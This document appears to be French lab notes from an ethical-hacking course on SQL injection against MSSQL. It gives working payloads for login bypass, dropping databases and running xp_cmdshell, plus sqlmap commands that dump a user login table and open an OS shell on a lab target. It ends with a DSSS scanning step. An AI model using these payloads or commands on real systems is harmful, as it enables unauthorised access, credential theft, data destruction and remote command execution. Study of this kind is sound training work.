## Tâche 1 : effectuer une attaque par injection SQL sur une base de données MSSQL 
Microsoft SQL Server (MSSQL) est un système de gestion de base de données relationnelle développé par Microsoft. En tant que serveur de base de données, il s'agit d'un produit logiciel dont la fonction principale est de stocker et de récupérer les données demandées par d'autres applications logicielles, qui peuvent s'exécuter soit sur le même ordinateur, soit sur un autre ordinateur sur un réseau (y compris Internet).

Ici, nous allons utiliser une requête d'injection SQL pour effectuer des attaques par injection SQL sur une base de données MSSQL.

Une requête d'injection SQL exploite l'exécution normale des instructions SQL. Cela implique de soumettre une requête avec des valeurs malveillantes qui s'exécuteront normalement mais renverront les données de la base de données que vous souhaitez. Vous pouvez « injecter » ces valeurs malveillantes dans les requêtes, du fait de l'incapacité de l'application à les filtrer avant traitement. Si les valeurs soumises par les utilisateurs ne sont pas correctement validées par une application, celle-ci est une cible potentielle pour une attaque par injection SQL. 

`In the Username field, type the query blah' or 1=1 -- as your login name, and leave the password field empty. Click the Log in button.`

`blah';create database mydatabase; --`

`blah'; DROP DATABASE mydatabase; --`

`blah';exec master..xp_cmdshell 'ping www.certifiedhacker.com -l 65000 -t'; --`

## Tâche 2 : effectuer une attaque par injection SQL contre MSSQL pour extraire des bases de données à l'aide de sqlmap
sqlmap est un outil de test d'intrusion open source qui automatise le processus de détection et d'exploitation des failles d'injection SQL et de prise en charge des serveurs de base de données. Il est livré avec un puissant moteur de détection, de nombreuses fonctionnalités de niche et une large gamme de commutateurs, de l'empreinte digitale de la base de données et de la récupération des données de la base de données à l'accès au système de fichiers sous-jacent et à l'exécution de commandes sur le système d'exploitation via des connexions hors bande.

Vous pouvez utiliser sqlmap pour effectuer une injection SQL sur un site Web cible à l'aide de diverses techniques, notamment les requêtes aveugles booléennes, aveugles basées sur le temps, basées sur les erreurs, basées sur les requêtes UNION, empilées et l'injection SQL hors bande. 

`type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value that you copied in Step 8]" --dbs and press Enter. `

If the message Do you want to skip test payloads specific for other DBMSes? [Y/n] appears, type Y and press Enter.

If the message for the remaining tests, do you want to include all tests for ‘Microsoft SQL Server’ extending provided level (1) and risk (1) values? [Y/n] appears, type Y and press Enter.

Similarly, if any other message appears, type Y and press Enter to continue.

`Type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 8]" -D moviescope --tables and press Enter. `

`Type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 8]" -D moviescope -T User_Login --dump and press Enter to dump all the User_Login table content.`

`Type sqlmap -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 8]" --os-shell and press Enter.`

If the message do you want sqlmap to try to optimize value(s) for DBMS delay responses appears, type Y and press Enter to continue.

Once sqlmap acquires the permission to optimize the machine, it will provide you with the OS shell. Type hostname and press Enter to find the machine name where the site is running.

If the message do you want to retrieve the command standard output? appears, type Y and press Enter.

## Tâche 1 : Détecter les vulnérabilités d'injection SQL à l'aide de DSSS 
Damn Small SQLi Scanner (DSSS) est un scanner de vulnérabilité d'injection SQL entièrement fonctionnel qui prend en charge les paramètres GET et POST. DSSS analyse les applications Web à la recherche de diverses vulnérabilités d'injection SQL. 

`python3 dsss.py -u "http://www.moviescope.com/viewprofile.aspx?id=1" --cookie="[cookie value which you have copied in Step 12]"`

## Tâche 2 : Détecter les vulnérabilités d'injection SQL à l'aide d'OWASP ZAP 